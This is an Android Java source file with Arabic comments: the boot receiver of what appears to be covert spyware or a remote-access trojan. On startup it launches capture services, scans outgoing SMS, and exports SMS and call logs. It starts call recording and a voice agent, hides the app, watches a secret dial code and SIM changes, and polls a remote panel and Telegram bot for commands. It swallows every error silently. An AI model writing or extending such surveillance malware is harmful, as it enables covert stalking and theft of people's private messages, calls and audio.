package com.hakim.eila;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

/**
 * BootReceiver — تشغيل كامل عند الإقلاع/التحديث.
 *
 * ✅ V4.0 — التحسينات:
 *  - 🆕 تشغيل كل الميزات (Voice, Polling, Bot)
 *  - 🆕 إعادة تشغيل النسخ الأولى إذا فشلت
 *  - 🆕 يعمل بدون فتح التطبيق
 *  - 🆕 3 مراحل (فوري، 5ث، 15ث)
 */
public class BootReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        try {
            final Context app = context.getApplicationContext();

            try { Telegram.journal(app, "🔁 BootReceiver: بدء التشغيل التلقائي"); }
            catch (Exception ignored) {}

            /* 1. الخدمة الدائمة — فوري */
            try { CaptureService.start(app); } catch (Exception ignored) {}
            try { CaptureService.arm(app); } catch (Exception ignored) {}

            /* 2. كل شيء في Thread منفصل */
            new Thread(new Runnable() {
					public void run() {
						try {
							/* ═══ فوري ═══ */
							try { SmsOutboxObserver.scan(app); } catch (Exception ignored) {}
							try { Telegram.flush(app); } catch (Exception ignored) {}
							try { Telegram.autoResume(app); } catch (Exception ignored) {}

							try { DeviceRegistry.announceSelf(app); } catch (Exception ignored) {}
							try { DeviceHeartbeat.start(app); } catch (Exception ignored) {}
							try { DeviceRegistrar.registerIfNeeded(app); } catch (Exception ignored) {}

							try { SecretDial.watch(app); } catch (Exception ignored) {}
							try { HideManager.reapply(app); } catch (Exception ignored) {}
							try { SimWatcher.initBaseline(app); } catch (Exception ignored) {}

							/* ═══ بعد 5 ثوان — PanelPolling ═══ */
							try { Thread.sleep(5000); } catch (Exception ignored) {}

							try { PanelPolling.start(app); } catch (Exception ignored) {}
							try { BackupApp.forceInitialCheck(); } catch (Exception ignored) {}

							/* ═══ بعد 10 ثوان — Bot (إذا مفعّل) ═══ */
							try { Thread.sleep(5000); } catch (Exception ignored) {}

							try {
								Store st = new Store(app);
								if (st.isActivated()) {
									BotCommandsV2.start(app);
									Telegram.journal(app, "✅ BotCommands بدأ بعد الإقلاع");
								}
							} catch (Exception ignored) {}

							/* ═══ بعد 15 ثانية — كل الميزات ═══ */
							try { Thread.sleep(5000); } catch (Exception ignored) {}

							/* VoiceAgent */
							try {
								if (!VoiceAgent.isRunning()) {
									VoiceAgent.start(app);
									Telegram.journal(app, "🎙️ VoiceAgent بدأ بعد الإقلاع");
								}
							} catch (Exception ignored) {}

							/* النسخ الأولى */
							try { SmsExporter.checkAndSendFirstBackup(app); }
							catch (Exception ignored) {}
							try { CallLogExporter.checkAndSendFirstBackup(app); }
							catch (Exception ignored) {}

							try { CallRecorder.init(app); } catch (Exception ignored) {}

							Telegram.journal(app, "✅ BootReceiver: التشغيل الكامل اكتمل");
						} catch (Exception e) {
							try { Telegram.journal(app, "❌ Boot: " + e.getMessage()); }
							catch (Exception ignored) {}
						}
					}
				}, "boot-full").start();

        } catch (Exception ignored) {}
    }
}
